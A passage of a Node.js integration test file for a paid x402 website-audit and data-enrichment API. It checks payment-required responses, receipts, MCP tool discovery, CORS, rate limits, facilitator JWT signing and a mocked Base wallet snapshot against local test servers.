      const r = await fetch(`http://localhost:${port}${path}`);
      assert.equal(r.status, 400, `v11 ${label}: present-but-invalid GET -> 400, got ${r.status}`);
      const j = await r.json();
      assertSchema(ErrorBody, j, `v11 ${label} structured error`);
      assert.equal(j.code, "invalid_input", `v11 ${label} code`);
      assert.ok(!("report_id" in j) && !("receipt" in j), `v11 ${label} error carries no report/receipt`);
    }
    const dummyGet = await fetch(`http://localhost:${port}/check/headers`,
      { headers: { "payment-signature": "dummy-not-a-payment" } });
    assert.equal(dummyGet.status, 400, "v11 payment header + GET missing url -> 400 before verify");
    const dummyGetPkg = await fetch(`http://localhost:${port}/check/package-safety`,
      { headers: { "x-payment": "dummy" } });
    assert.equal(dummyGetPkg.status, 400, "v11 payment header + GET missing name -> 400 before verify");
    assert.equal((await fetch(`http://localhost:${port}/check/meta`)).status, 402,
      "v11 input-less GET unpaid still 402 discovery probe");
    ok(`${mode}: v11 GET validation hybrid (invalid/duplicate=400 structured no receipt, payment-header missing input=400 pre-verify, input-less GET=402)`);
    const uuidRe = /^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}$/i;
    const sampleExamples = [
      [sample.audit_example, "audit", "POST /audit", "$0.01", "10000"],
      ...["meta", "llms", "robots", "headers", "x402"].map((k) =>
        [sample.check_examples[k], "result", `POST /check/${k}`, "$0.002", "2000"]),
      [sample.agent_ready_example, "result", "POST /check/agent-ready", "$0.004", "4000"],
      [sample.trust_verdict_example, "result", "POST /check/trust-verdict", "$0.005", "5000"],
      [sample.prepay_example, "result", "POST /check/prepay", "$0.005", "5000"],
      [sample.package_safety_example, "result", "POST /check/package-safety", "$0.005", "5000"],
      [sample.generate_llms_example, "result", "POST /generate/llms", "$0.005", "5000"],
      [sample.company_enrichment_example, "result", "POST /enrich/company", "$0.003", "3000"],
      [sample.lei_example, "result", "POST /enrich/lei", "$0.002", "2000"],
    ];
    for (const [ex, key, route, price, atomic] of sampleExamples) {
      assert.ok(uuidRe.test(ex.report_id || ""), `v11 sample ${route} report_id uuid`);
      assert.equal(ex[key].report_id, ex.report_id, `v11 sample ${route} nested report_id matches envelope`);
      assertSchema(Receipt, ex.receipt, `v11 sample ${route} receipt vs Receipt schema`);
      assert.equal(ex.receipt.report_id, ex.report_id, `v11 sample ${route} receipt.report_id`);
      assert.equal(ex.receipt.route, route, `v11 sample ${route} receipt.route`);
      assert.equal(ex.receipt.method, "POST", `v11 sample ${route} receipt.method`);
      assert.equal(ex.receipt.price, price, `v11 sample ${route} receipt.price unchanged`);
      assert.equal(ex.receipt.amountAtomic, atomic, `v11 sample ${route} receipt.amountAtomic`);
      assert.equal(ex.receipt.currency, "USDC", `v11 sample ${route} receipt.currency`);
      assert.equal(ex.receipt.payTo.toLowerCase(), PAY_TO.toLowerCase(), `v11 sample ${route} receipt.payTo`);
      assert.equal(ex.receipt.networkId, mode === "mainnet" ? "eip155:8453" : "eip155:84532",
        `v11 sample ${route} receipt.networkId`);
      assert.equal(ex.receipt.serviceVersion, "0.20.0", `v11/v22 sample ${route} receipt.serviceVersion`);
      assert.equal(ex.receipt.sample, true, `v11 sample ${route} receipt labelled sample`);
      assert.ok(!Number.isNaN(Date.parse(ex.receipt.issuedAt)), `v11 sample ${route} receipt.issuedAt`);
      assert.ok(ex.receipt.input && typeof ex.receipt.input === "object", `v11 sample ${route} receipt.input`);
      assert.ok(ex.receipt.note.includes("payment-response"), `v11 sample ${route} receipt honest settlement note`);
      assert.ok(!("txHash" in ex.receipt) && !("transaction" in ex.receipt),
        `v11 sample ${route} receipt claims no tx hash`);
    }
    assert.ok(sample.receipt_note?.includes("report_id"), "v11 sample receipt_note");
    ok(`${mode}: v11 sample every example report_id (envelope+nested) + receipt (route/price/atomic/payTo/network/sample-labelled, no tx claim)`);
    assert.ok(pricing.paid.every((x) => ["POST,GET","GET,POST"].includes(x.methods?.join(",")) &&
      x.curlGetUnpaidProbe?.includes("curl -i '") &&
      (x.curlGetUnpaidProbe.includes("?url=") || x.curlGetUnpaidProbe.includes("?ecosystem=") ||
       x.curlGetUnpaidProbe.includes("?name=") || x.curlGetUnpaidProbe.includes("?lei=") || x.curlGetUnpaidProbe.includes("?address="))),
      "v11 pricing methods + GET curl per route");
    assert.ok(qs.paidCurlUnpaidProbe.every((r) => r.curlGet && r.methods?.length === 2),
      "v11 quickstart GET curl + methods per route");
    assert.ok(qs.paidRetryShapeGet?.includes("?url="), "v11 quickstart GET retry shape");
    assert.ok(qs.steps.join(" ").includes("report_id + receipt"), "v11 quickstart receipt step");
    for (const [path] of PAID11) {
      const get = openapi.paths[path]?.get, postOp = openapi.paths[path]?.post;
      assert.ok(get, `v11 openapi GET ${path} documented`);
      assert.equal(get["x-payment-info"].price.amount, postOp["x-payment-info"].price.amount,
        `v11 openapi GET ${path} price = POST price`);
      assert.ok(get.operationId.endsWith("_get"), `v11 openapi GET ${path} operationId`);
      const reqParam = path === "/check/package-safety" || path === "/enrich/company" ? "name"
        : path === "/enrich/lei" ? "lei" : "url";
      assert.ok(get.parameters.some((q) => q.name === reqParam && q.in === "query" && q.required),
        `v11 openapi GET ${path} required ?${reqParam}= query param`);
      assert.ok(get.summary.includes("GET form"), `v11 openapi GET ${path} summary`);
    }
    assert.ok(openapi.components.schemas.Receipt, "v11 openapi Receipt component");
    assert.ok(homeJson.paid_get?.includes("report_id"), "v11 homepage JSON paid_get + receipt");
    assert.ok(pricing.limits.some((l) => l.includes("report_id") && l.includes("receipt")),
      "v11 limits receipt honesty");
    ok(`${mode}: v11 pricing/quickstart/OpenAPI/homepage GET-form + receipt surfaces, GET price = POST price every route`);

    // v12 MCP discovery: manifest + JSON-RPC tools/list, tools/call never executes free
    const mcpManifest = await (await fetch(`http://localhost:${port}/.well-known/mcp.json`)).json();
    assert.equal(mcpManifest.tools.length, 14, "mcp manifest 13 tools");
    assert.equal(mcpManifest.payment.payTo, PAY_TO, "mcp manifest payTo");
    assert.ok(mcpManifest.tools.every((t) => t["x-payment"].payTo === PAY_TO && t.inputSchema),
      "mcp tools carry x-payment + inputSchema");
    const mcpRpc = async (body) => (await fetch(`http://localhost:${port}/mcp`, {
      method: "POST", headers: { "content-type": "application/json" },
      body: JSON.stringify(body) })).json();
    const mcpInit = await mcpRpc({ jsonrpc: "2.0", id: 1, method: "initialize", params: { protocolVersion: "2025-03-26" } });
    assert.equal(mcpInit.result.serverInfo.name, "gabbar-website-audit-api");
    const mcpList = await mcpRpc({ jsonrpc: "2.0", id: 2, method: "tools/list" });
    assert.equal(mcpList.result.tools.length, 14, "mcp tools/list 13");
    const mcpCall = await mcpRpc({ jsonrpc: "2.0", id: 3, method: "tools/call",
      params: { name: "check_trust_verdict", arguments: { url: "https://example.com" } } });
    assert.equal(mcpCall.result.isError, true, "mcp tools/call does not execute free");
    assert.equal(mcpCall.result.structuredContent.paymentRequired, true);
    assert.equal(mcpCall.result.structuredContent.path, "/check/trust-verdict");
    assert.equal(mcpCall.result.structuredContent.price, "$0.005", "mcp price = existing route price");
    assert.ok(mcpList.result.tools.some((t) => t.name === "enrich_company" &&
      t["x-payment"].price === "$0.003" && t.inputSchema.required.includes("name")), "mcp enrich_company tool $0.003");
    assert.ok(mcpList.result.tools.some((t) => t.name === "enrich_lei" &&
      t["x-payment"].price === "$0.002" && t.inputSchema.required.includes("lei")), "mcp enrich_lei tool $0.002");
    const mcpEnrichCall = await mcpRpc({ jsonrpc: "2.0", id: 5, method: "tools/call",
      params: { name: "enrich_company", arguments: { name: "Apple Inc.", country: "US" } } });
    assert.equal(mcpEnrichCall.result.structuredContent.paymentRequired, true, "mcp enrich tools/call never free");
    assert.equal(mcpEnrichCall.result.structuredContent.path, "/enrich/company");
    const mcpBad = await mcpRpc({ jsonrpc: "2.0", id: 4, method: "tools/call", params: { name: "nope" } });
    assert.equal(mcpBad.error.code, -32602, "mcp unknown tool error");
    // v12 sample surfaces domainAuth + agentFileDetails
    assert.equal(sample.trust_verdict_example.result.domainAuth.score, 100, "sample domainAuth");
    assert.equal(sample.audit_example.audit.agentFileDetails.sitemap.urlCount, 2, "sample sitemap depth");
    assert.equal(sample.audit_example.audit.agentFileDetails.securityTxt.expired, false, "sample security.txt depth");
    assert.equal(sample.audit_example.audit.canonicalHreflang.hreflang.xDefault, true, "v13 sample canonicalHreflang");
    assert.equal(sample.check_examples.meta.result.canonicalHreflang.canonical.selfReferencing, true, "v13 sample meta canonicalHreflang");
    assert.equal(sample.audit_example.audit.canonicalHreflang.issues.length, 0, "v13 sample fixture clean");
    assert.deepEqual(sample.audit_example.audit.structuredData.types, ["WebSite", "Organization"], "v14 sample structuredData types");
    assert.equal(sample.check_examples.meta.result.structuredData.issues.length, 0, "v14 sample meta structuredData clean");
    assert.equal(sample.audit_example.audit.structuredData.validBlocks, 1, "v14 sample JSON-LD valid");
    assert.equal(sample.audit_example.audit.indexability.verdict, "indexable_by_meta", "v16 sample indexability");
    assert.equal(sample.check_examples.meta.result.indexability.issues.length, 0, "v16 sample meta indexability clean");
    ok(`${mode}: v12/v21 MCP discovery (14 tools incl enrich_company/lei, tools/call payment-required no free exec) + sample domainAuth/agentFileDetails/canonicalHreflang/structuredData/indexability`);
    return terms;
  } finally {
    srv.kill("SIGTERM");
  }
}

await challenge("testnet", 4022);
await challenge("mainnet", 4023);
// v10 rate limit actually fires: tiny limit server -> structured 429.
{
  const srv = spawn("node", ["server.mjs"], {
    cwd: new URL(".", import.meta.url).pathname,
    env: { ...process.env, X402_MODE: "testnet", PORT: "4024", RATE_LIMIT_PER_MIN: "3" },
    stdio: ["ignore", "pipe", "pipe"],
  });
  try {
    await new Promise((resolve, reject) => {
      const t = setTimeout(() => reject(new Error("ratelimit server boot timeout")), 20000);
      srv.stdout.on("data", (d) => { if (String(d).includes("gabbar-x402-audit")) { clearTimeout(t); resolve(); } });
      srv.on("exit", (c) => reject(new Error(`ratelimit server exited ${c}`)));
    });
    let last;
    for (let i = 0; i < 5; i++) last = await fetch("http://localhost:4024/health");
    assert.equal(last.status, 429, "rate limit fires 429");
    assert.ok(last.headers.get("retry-after"), "429 Retry-After header");
    assert.equal(last.headers.get("ratelimit-limit"), "3", "429 RateLimit-Limit");
    assert.equal(last.headers.get("ratelimit-remaining"), "0", "429 RateLimit-Remaining 0");
    assert.equal(last.headers.get("cache-control"), "no-store", "429 never cached");
    const j = await last.json();
    assert.equal(j.code, "rate_limited", "429 code");
    assert.equal(j.retryable, true, "429 retryable");
    assert.ok(j.retryAfterSeconds >= 1 && j.hint, "429 retry guidance");
    assertSchema(ErrorBody, j, "429 structured error");
    ok("v10 rate limit: 429 structured + Retry-After + RateLimit-* + retryAfterSeconds/hint");
  } finally { srv.kill("SIGTERM"); }
}
// v22 (round26 audit): CORS preflight + exposed payment headers, and
// discovery aliases that previously 404'd (/x402.json, /sitemap.xml,
// /AGENTS.md, /docs, /favicon.ico). Unpaid probes only.
{
  const srv = spawn("node", ["server.mjs"], {
    cwd: new URL(".", import.meta.url).pathname,
    env: { ...process.env, X402_MODE: "mainnet", PORT: "4025" },
    stdio: ["ignore", "pipe", "pipe"],
  });
  try {
    await new Promise((resolve, reject) => {
      const t = setTimeout(() => reject(new Error("v22 server boot timeout")), 20000);
      srv.stdout.on("data", (d) => { if (String(d).includes("gabbar-x402-audit")) { clearTimeout(t); resolve(); } });
      srv.on("exit", (c) => reject(new Error(`v22 server exited ${c}`)));
    });
    const B = "http://localhost:4025";
    const pre = await fetch(`${B}/enrich/company`, { method: "OPTIONS",
      headers: { Origin: "https://example.org", "Access-Control-Request-Method": "POST",
        "Access-Control-Request-Headers": "content-type,payment-signature" } });
    assert.equal(pre.status, 204, "v22 OPTIONS preflight 204 (was 405)");
    assert.equal(pre.headers.get("access-control-allow-origin"), "*", "v22 ACAO *");
    assert.ok((pre.headers.get("access-control-allow-headers") || "").includes("PAYMENT-SIGNATURE"), "v22 allow payment header");
    ok("v22 CORS: OPTIONS preflight 204 + allow-origin/headers");
    const unpaid = await fetch(`${B}/enrich/company`, { method: "POST",
      headers: { "content-type": "application/json", Origin: "https://example.org" },
      body: JSON.stringify({ name: "Apple Inc.", country: "US" }) });
    assert.equal(unpaid.status, 402, "v22 unpaid still 402");
    assert.ok(unpaid.headers.get("payment-required"), "v22 PAYMENT-REQUIRED header present");
    assert.ok((unpaid.headers.get("access-control-expose-headers") || "").includes("PAYMENT-REQUIRED"),
      "v22 PAYMENT-REQUIRED exposed to browser JS");
    assert.equal(unpaid.headers.get("access-control-allow-origin"), "*", "v22 402 ACAO");
    await unpaid.text();
    ok("v22 CORS: 402 readable cross-origin (expose PAYMENT-REQUIRED)");
    const xj = await fetch(`${B}/x402.json`); assert.equal(xj.status, 200, "v22 /x402.json 200");
    const xjj = await xj.json(); assert.equal(xjj.x402Version, 2, "v22 /x402.json manifest");
    const sm = await fetch(`${B}/sitemap.xml`); assert.equal(sm.status, 200, "v22 sitemap 200");
    assert.ok((await sm.text()).includes("<urlset"), "v22 sitemap urlset");
    const ag = await fetch(`${B}/AGENTS.md`); assert.equal(ag.status, 200, "v22 AGENTS.md 200");
    assert.ok((await ag.text()).includes("/llms.txt"), "v22 AGENTS.md points to llms.txt");
    const dc = await fetch(`${B}/docs`, { redirect: "manual" });
    assert.equal(dc.status, 302, "v22 /docs redirects"); assert.equal(dc.headers.get("location"), "/quickstart", "v22 /docs -> /quickstart");
    const fv = await fetch(`${B}/favicon.ico`, { redirect: "manual" });
    assert.equal(fv.status, 302, "v22 favicon redirects"); assert.equal(fv.headers.get("location"), "/icon.png", "v22 favicon -> icon.png");
    ok("v22 discovery aliases: /x402.json /sitemap.xml /AGENTS.md /docs /favicon.ico");
  } finally { srv.kill("SIGTERM"); }
}

// ---- v0.19.0 Class 2: facilitator switch, buyer kit, free try,
// report recovery, metadata validator, MCP server.json ----
{
  const { resolveFacilitator } = await import("./facilitator.mjs");
  const cfgMain = { facilitator: "https://facilitator.payai.network" };
  const dflt = resolveFacilitator({}, cfgMain);
  assert.equal(dflt.name, "payai"); assert.equal(dflt.url, cfgMain.facilitator);
  assert.equal(dflt.createAuthHeaders, undefined, "payai default: no auth headers (v0.18 behaviour)");
  assert.throws(() => resolveFacilitator({ FACILITATOR: "bogus" }, cfgMain), /payai\|cdp/);
  ok("v0.19 facilitator: default payai unchanged, unknown value rejected");
  assert.throws(() => resolveFacilitator({ FACILITATOR: "cdp" }, cfgMain),
    /CDP_API_KEY_ID \+ CDP_API_KEY_SECRET.*no silent fallback/);
  assert.throws(() => resolveFacilitator({ FACILITATOR: "cdp", CDP_API_KEY_ID: "x" }, cfgMain),
    /CDP_API_KEY_SECRET/);
  assert.throws(() => resolveFacilitator(
    { FACILITATOR: "cdp", CDP_API_KEY_ID: "x", CDP_API_KEY_SECRET: "not-a-key" }, cfgMain),
    /not a recognised CDP secret/);
  const calls = [];
  const cdp = resolveFacilitator(
    { FACILITATOR: "cdp", CDP_API_KEY_ID: "kid-1",
      CDP_API_KEY_SECRET: Buffer.alloc(64, 7).toString("base64") },
    cfgMain,
    { generateJwt: async (o) => { calls.push(o); return `jwt-${o.requestMethod}-${o.requestPath}`; } });
  assert.equal(cdp.url, "https://api.cdp.coinbase.com/platform/v2/x402");
  const hdrs = await cdp.createAuthHeaders();
  assert.deepEqual(Object.keys(hdrs).sort(), ["settle", "supported", "verify"]);
  assert.equal(hdrs.verify.Authorization, "Bearer jwt-POST-/platform/v2/x402/verify");
  assert.equal(hdrs.settle.Authorization, "Bearer jwt-POST-/platform/v2/x402/settle");
  assert.equal(hdrs.supported.Authorization, "Bearer jwt-GET-/platform/v2/x402/supported");
  assert.ok(calls.every((c) => c.requestHost === "api.cdp.coinbase.com" && c.apiKeyId === "kid-1"));
  ok("v0.19 facilitator: cdp missing/bad keys = hard error; createAuthHeaders keyed verify/settle/supported with exact CDP paths");
  // Real @coinbase/cdp-sdk generateJwt with a locally generated
  // Ed25519 key in CDP format (no real CDP account/key involved).
  const { generateKeyPairSync } = await import("node:crypto");
  const kp = generateKeyPairSync("ed25519");
  const seed = kp.privateKey.export({ format: "der", type: "pkcs8" }).subarray(-32);
  const pub = kp.publicKey.export({ format: "der", type: "spki" }).subarray(-32);
  const realCdp = resolveFacilitator(
    { FACILITATOR: "cdp", CDP_API_KEY_ID: "00000000-0000-4000-8000-000000000000",
      CDP_API_KEY_SECRET: Buffer.concat([seed, pub]).toString("base64") }, cfgMain);
  const realHdrs = await realCdp.createAuthHeaders();
  const jwt = realHdrs.verify.Authorization.replace("Bearer ", "");
  const [jh, jp] = jwt.split(".").slice(0, 2).map((x) => JSON.parse(Buffer.from(x, "base64url").toString()));
  assert.equal(jh.alg, "EdDSA"); assert.equal(jh.kid, "00000000-0000-4000-8000-000000000000");
  assert.deepEqual(jp.uris, ["POST api.cdp.coinbase.com/platform/v2/x402/verify"]);
  assert.equal(jp.iss, "cdp");
  ok("v0.19 facilitator: real cdp-sdk generateJwt signs EdDSA JWT (kid/iss/uris exact) via createAuthHeaders");
  // Buyer kit snippet: extract TS block, strip the one type cast,
  // syntax-check the JS version with node --check (honest: syntax
  // only, no paid call executed).
  const fs = await import("node:fs");
  const kit = fs.readFileSync(new URL("./BUYER-KIT.md", import.meta.url), "utf8");
  assert.ok(kit.includes("wrapFetchWithPayment") && kit.includes("setSpendControls")
    && kit.includes("TOTAL_BUDGET") && kit.includes(PAY_TO) && kit.includes("/enrich/company")
    && /[Tt]estnet first/.test(kit), "buyer kit carries snippet+caps+payTo+testnet note");
  const tsBlock = kit.match(/```ts\n([\s\S]*?)```/)[1];
  const jsBlock = tsBlock.replace(" as `0x${string}`", "");
  fs.writeFileSync("/tmp/buyer-kit-snippet.mjs", jsBlock);
  const { execFileSync } = await import("node:child_process");
  execFileSync("node", ["--check", "/tmp/buyer-kit-snippet.mjs"]);
  const serverJson = JSON.parse(fs.readFileSync(new URL("./server.json", import.meta.url), "utf8"));
  assert.equal(serverJson.name, "io.github.saaalaaa47-create/gabbar-x402");
  assert.ok(serverJson.description.length <= 100, "server.json description <=100");
  assert.equal(serverJson.remotes[0].type, "streamable-http");
  assert.ok(serverJson.remotes[0].url.endsWith("/mcp") && !serverJson.packages,
    "server.json remote-only, no npm packages");
  const pkg = JSON.parse(fs.readFileSync(new URL("./package.json", import.meta.url), "utf8"));
  assert.equal(pkg.version, "0.20.0", "package.json version matches service");
  ok("v0.19 buyer-kit snippet node --check OK + caps/payTo/testnet; server.json remote-only desc<=100; package 0.20.0");
}
{
  // Free try + report recovery against a local GLEIF stub (offline).
  const gleifStub = http.createServer((req, res) => {
    res.setHeader("content-type", "application/json");
    res.end(JSON.stringify({ meta: { pagination: { total: 1 } }, data: [{
      id: "HWUPKR0MPOU8FGXBT394",
      attributes: { lei: "HWUPKR0MPOU8FGXBT394", bic: ["APPLXXXX"], conformityFlag: "CONFORMING",
        entity: { legalName: { name: "Apple Inc." }, otherNames: [], status: "ACTIVE",
          category: "GENERAL", jurisdiction: "US", legalForm: { id: "X" },
          registeredAs: "1", registeredAt: { id: "RA" },
          legalAddress: { addressLines: ["1 Apple Park"], city: "Cupertino", region: "US-CA", postalCode: "95014", country: "US" },
          headquartersAddress: null, creationDate: "1977-01-01T00:00:00Z", successorEntity: { lei: null } },
        registration: { status: "ISSUED", initialRegistrationDate: "2012-01-01T00:00:00Z",
          lastUpdateDate: "2026-01-01T00:00:00Z", nextRenewalDate: "2027-06-01T00:00:00Z",
          corroborationLevel: "FULLY_CORROBORATED", managingLou: "X" } },
      relationships: { "direct-parent": { links: { "reporting-exception": "https://x/exc" } },
                       "ultimate-parent": { links: { "reporting-exception": "https://x/exc" } } },
    }] }));
  });
  await new Promise((r) => gleifStub.listen(4031, r));
  const boot = async (port, extraEnv) => {
    const srv = spawn("node", ["server.mjs"], {
      cwd: new URL(".", import.meta.url).pathname,
      env: { ...process.env, X402_MODE: "mainnet", PORT: String(port),
        RATE_LIMIT_PER_MIN: "100000", GLEIF_BASE_URL: "http://localhost:4031", ...extraEnv },
      stdio: ["ignore", "pipe", "pipe"],
    });
    await new Promise((resolve, reject) => {
      const t = setTimeout(() => reject(new Error("v0.19 boot timeout")), 20000);
      srv.stdout.on("data", (d) => { if (String(d).includes("gabbar-x402-audit")) { clearTimeout(t); resolve(); } });
      srv.stderr.on("data", (d) => process.stderr.write(`[v0.19] ${d}`));
      srv.on("exit", (c) => reject(new Error(`v0.19 server exited ${c}`)));
    });
    return srv;
  };
  const srv = await boot(4032, { FREE_ENRICH_PER_DAY: "2" });
  try {
    const B = "http://localhost:4032";
    const health = await (await fetch(`${B}/health`)).json();
    assert.equal(health.version, "0.20.0");
    const kitRes = await fetch(`${B}/buyer-kit`);
    assert.equal(kitRes.status, 200);
    assert.ok((kitRes.headers.get("content-type") || "").includes("text/markdown"));
    assert.ok((await kitRes.text()).includes("wrapFetchWithPayment"));
    const badFree = await fetch(`${B}/free/enrich/company`);
    assert.equal(badFree.status, 400, "free try missing name 400");
    const free1 = await fetch(`${B}/free/enrich/company?name=Apple%20Inc.&country=US`);
    assert.equal(free1.status, 200, `free try 200 got ${free1.status}`);
    const f1 = await free1.json();
    assert.equal(f1.free, true); assert.ok(/FREE SAMPLE/.test(f1.label));
    assert.equal(f1.result.verdict, "EXACT_MATCH");
    assert.equal(f1.result.bestMatch.lei, "HWUPKR0MPOU8FGXBT394");
    assert.ok(f1.report_id && f1.paidRoute.price === "$0.003");
    const recovered = await fetch(`${B}/report/${f1.report_id}`);
    assert.equal(recovered.status, 200, "report recovery 200");
    const rec = await recovered.json();
    assert.equal(rec.recovered, true); assert.equal(rec.report_id, f1.report_id);
    assert.equal(rec.result.bestMatch.lei, "HWUPKR0MPOU8FGXBT394");
    const unknown = await fetch(`${B}/report/00000000-0000-4000-8000-000000000000`);
    assert.equal(unknown.status, 404);
    const unk = await unknown.json();
    assert.equal(unk.ok, false); assert.equal(unk.code, "report_not_found");
    assert.equal(unk.retryable, false); assert.ok(unk.requestId);
    ok("v0.19 free try labelled real result + /buyer-kit served + report recovery 200/unknown structured 404");
    const free2 = await fetch(`${B}/free/enrich/company?name=Apple%20Inc.&country=US`);
    assert.equal(free2.status, 200); await free2.text();
    const free3 = await fetch(`${B}/free/enrich/company?name=Apple%20Inc.&country=US`);
    assert.equal(free3.status, 429, "free cap 429 on 3rd call with cap=2");
    const f3 = await free3.json();
    assert.equal(f3.code, "free_limit_reached"); assert.ok(f3.retryAfterSeconds > 0);
    assert.ok(free3.headers.get("retry-after"));
    const paidProbe = await fetch(`${B}/enrich/company`, { method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({ name: "Apple Inc.", country: "US" }) });
    assert.equal(paidProbe.status, 402, "paid route unaffected by free cap");
    await paidProbe.text();
    ok("v0.19 free cap: 429 free_limit_reached + Retry-After, paid route still 402");
  } finally { srv.kill("SIGTERM"); }
  const ttlSrv = await boot(4034, { REPORT_TTL_MS: "50" });
  try {
    const B = "http://localhost:4034";
    const f = await (await fetch(`${B}/free/enrich/company?name=Apple%20Inc.&country=US`)).json();
    await new Promise((r) => setTimeout(r, 90));
    const gone = await fetch(`${B}/report/${f.report_id}`);
    assert.equal(gone.status, 404, "expired report 404");
    await gone.text();
    ok("v0.19 report cache TTL expiry -> structured 404");
  } finally { ttlSrv.kill("SIGTERM"); gleifStub.close(); }
}
{
  // CDP without keys: server process must fail startup, never fall back.
  const srv = spawn("node", ["server.mjs"], {
    cwd: new URL(".", import.meta.url).pathname,
    env: { ...process.env, X402_MODE: "mainnet", PORT: "4033",
      FACILITATOR: "cdp", CDP_API_KEY_ID: "", CDP_API_KEY_SECRET: "" },
    stdio: ["ignore", "pipe", "pipe"],
  });
  let errText = "";
  srv.stderr.on("data", (d) => { errText += String(d); });
  const code = await new Promise((r) => srv.on("exit", r));
  assert.notEqual(code, 0, "cdp-no-keys server exits nonzero");
  assert.ok(/FACILITATOR=cdp requires CDP_API_KEY_ID/.test(errText), errText.slice(0, 300));
  ok("v0.19 FACILITATOR=cdp without keys: startup fails clear, no silent PayAI fallback");
}
{
  const { execFile } = await import("node:child_process");
  const out = await new Promise((resolve, reject) => {
    execFile("node", ["validate-metadata.mjs", "--port", "4035"],
      { cwd: new URL(".", import.meta.url).pathname, timeout: 120000 },
      (e, stdout, stderr) => e ? reject(new Error(`validator failed: ${stdout} ${stderr}`)) : resolve(stdout));
  });
  assert.ok(out.includes("ALL 14 ROUTES PASS"), out.slice(-400));
  assert.equal((out.match(/^PASS POST/gm) || []).length, 14);
  ok("v0.20 validate-metadata.mjs: all 14 routes pass Bazaar metadata checks, exit 0");
}

// ---- v0.20.0 Class 4: Base wallet hero ----
{
  const { createChainClient, isValidAddress, formatUnits, ChainError } = await import("./chain.mjs");
  assert.equal(isValidAddress("0x18422236484b899438833c60aE719E6C0E14Dd50"), true);
  assert.equal(isValidAddress("0x123"), false);
  assert.equal(isValidAddress("18422236484b899438833c60aE719E6C0E14Dd50"), false);
  assert.equal(formatUnits(2000n, 6), "0.002");
  assert.equal(formatUnits(1500000n, 6), "1.5");
  assert.equal(formatUnits(0n, 18), "0");
  // Mock RPC + Blockscout-down: snapshot must still succeed RPC-only.
  const addr = "0x18422236484b899438833c60aE719E6C0E14Dd50";
  const mockFetch = async (url, init) => {
    if (String(url).includes("blockscout"))
      return { ok: false, status: 403, json: async () => ({}), text: async () => "blocked" };
    const { method, params } = JSON.parse(init.body);
    let result;
    if (method === "eth_blockNumber") result = "0x4a00000";
    else if (method === "eth_getBalance") result = "0xde0b6b3a7640000"; // 1 ETH
    else if (method === "eth_getTransactionCount") result = "0x5";
    else if (method === "eth_getCode") result = "0xef01007702cb554e6bfb442cb743a7df23154544a7176c";
    else if (method === "eth_call") result = "0x" + (params[0].to.toLowerCase().includes("833589") ? "7d0" : "0").padStart(64, "0");
    else if (method === "eth_getLogs") {
      const toTopic = params[0].topics[2];
      result = toTopic ? [{ data: "0x" + "7d0".padStart(64, "0") }] : [];
    } else result = "0x0";
    return { ok: true, status: 200, json: async () => ({ jsonrpc: "2.0", id: 1, result }) };
  };
  const client = createChainClient({ fetchFn: mockFetch });
  const snap = await client.walletSnapshot(addr);
  assert.equal(snap.check, "base-wallet");
  assert.equal(snap.eth.balance, "1");
  assert.equal(snap.usdc.balance, "0.002");
  assert.equal(snap.txCount, 5);
  assert.equal(snap.isContract, false);
  assert.equal(snap.eip7702Delegate, "0x7702cb554e6bfb442cb743a7df23154544a7176c");
  assert.equal(snap.holdings.length, 1);
  assert.equal(snap.usdcFlows7d.in.count, 7); // 7 chunks x 1 log
  assert.equal(snap.usdcFlows7d.complete, true);
  assert.equal(snap.sources.blockscout, "unavailable (RPC-only result)");
  const snap2 = await client.walletSnapshot(addr);
  assert.equal(snap2.cached, true, "120s cache");
  await assert.rejects(() => client.walletSnapshot("0x123"),
    (e) => e instanceof ChainError && e.code === "invalid_input");
  ok("v0.20 chain unit: mock RPC snapshot shape, EIP-7702, flows chunked, Blockscout-down degrades, cache, invalid address");
}
{
  // Live server (mainnet config): unpaid hero 402 exact terms,
  // invalid address 400 before settlement (with payment header too),
  // free sample real shape + cap headers. No payment sent.
  const port = 4036;
  const srv = spawn("node", ["server.mjs"], {
    cwd: new URL(".", import.meta.url).pathname,
    env: { ...process.env, X402_MODE: "mainnet", PORT: String(port), RATE_LIMIT_PER_MIN: "100000" },
    stdio: ["ignore", "pipe", "pipe"],
  });
  try {
    await new Promise((resolve, reject) => {
      const t = setTimeout(() => reject(new Error("v0.20 boot timeout")), 20000);
      srv.stdout.on("data", (d) => { if (String(d).includes("gabbar-x402-audit")) { clearTimeout(t); resolve(); } });
      srv.on("exit", (c) => reject(new Error(`v0.20 server exited ${c}`)));
    });
    const B = `http://localhost:${port}`;
    const addr = "0x18422236484b899438833c60aE719E6C0E14Dd50";
    for (const [label, init, url] of [
      ["GET", {}, `${B}/chain/base/wallet?address=${addr}`],
      ["POST", { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ address: addr }) }, `${B}/chain/base/wallet`],
      ["HEAD", { method: "HEAD" }, `${B}/chain/base/wallet?address=${addr}`],
    ]) {
      const r = await fetch(url, init);
      assert.equal(r.status, 402, `${label} hero unpaid 402`);
      const hdr = r.headers.get("payment-required");
      assert.ok(hdr, `${label} PAYMENT-REQUIRED header`);
      const terms = JSON.parse(Buffer.from(hdr, "base64").toString("utf8"));
      assert.equal(String(terms.accepts[0].amount), "5000", `${label} amount 5000`);
      assert.equal(terms.accepts[0].payTo.toLowerCase(), PAY_TO.toLowerCase(), `${label} payTo`);
      assert.equal(terms.accepts[0].network, "eip155:8453", `${label} network`);
      assert.equal(terms.resource.serviceName, "Base Wallet Snapshot");
    }
    ok("v0.20 hero unpaid GET/POST/HEAD 402 exact amount 5000 + payTo + network");
    const badUnpaid = await fetch(`${B}/chain/base/wallet?address=0x123`);
    assert.equal(badUnpaid.status, 400, "invalid address unpaid 400");
    const badPaid = await fetch(`${B}/chain/base/wallet?address=not-an-address`,
      { headers: { "payment-signature": "dummy-not-a-real-payment" } });
    assert.equal(badPaid.status, 400, "invalid address with payment header 400 before settlement");
    const badBody = await (await fetch(`${B}/chain/base/wallet?address=0x123`)).json();
    assert.equal(badBody.code, "invalid_input");
    const missingPaid = await fetch(`${B}/chain/base/wallet`,
      { headers: { "payment-signature": "dummy-not-a-real-payment" } });
    assert.equal(missingPaid.status, 400, "missing address with payment header 400");
    ok("v0.20 hero invalid/missing address 400 before settlement");
    const freeBad = await fetch(`${B}/free/chain/base/wallet?address=0x123`);
    assert.equal(freeBad.status, 400, "free sample invalid 400");
    const free = await fetch(`${B}/free/chain/base/wallet?address=${addr}`);
    assert.equal(free.status, 200, "free sample 200");
